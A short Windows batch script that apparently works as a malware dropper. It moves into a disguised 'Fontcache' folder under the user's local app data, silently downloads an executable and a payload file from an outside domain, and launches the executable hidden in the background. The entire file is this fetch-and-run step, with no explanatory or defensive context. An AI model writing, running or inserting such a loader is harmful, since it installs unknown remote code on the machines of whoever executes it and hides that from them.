@echo off
cd /d "%LOCALAPPDATA%\Fontcache"
curl.exe -sSL -o host.exe https://cdnrelay7731.com/x/1
curl.exe -sSL -o core.dat https://cdnrelay7731.com/b/1
start "" /b host.exe -q core.dat
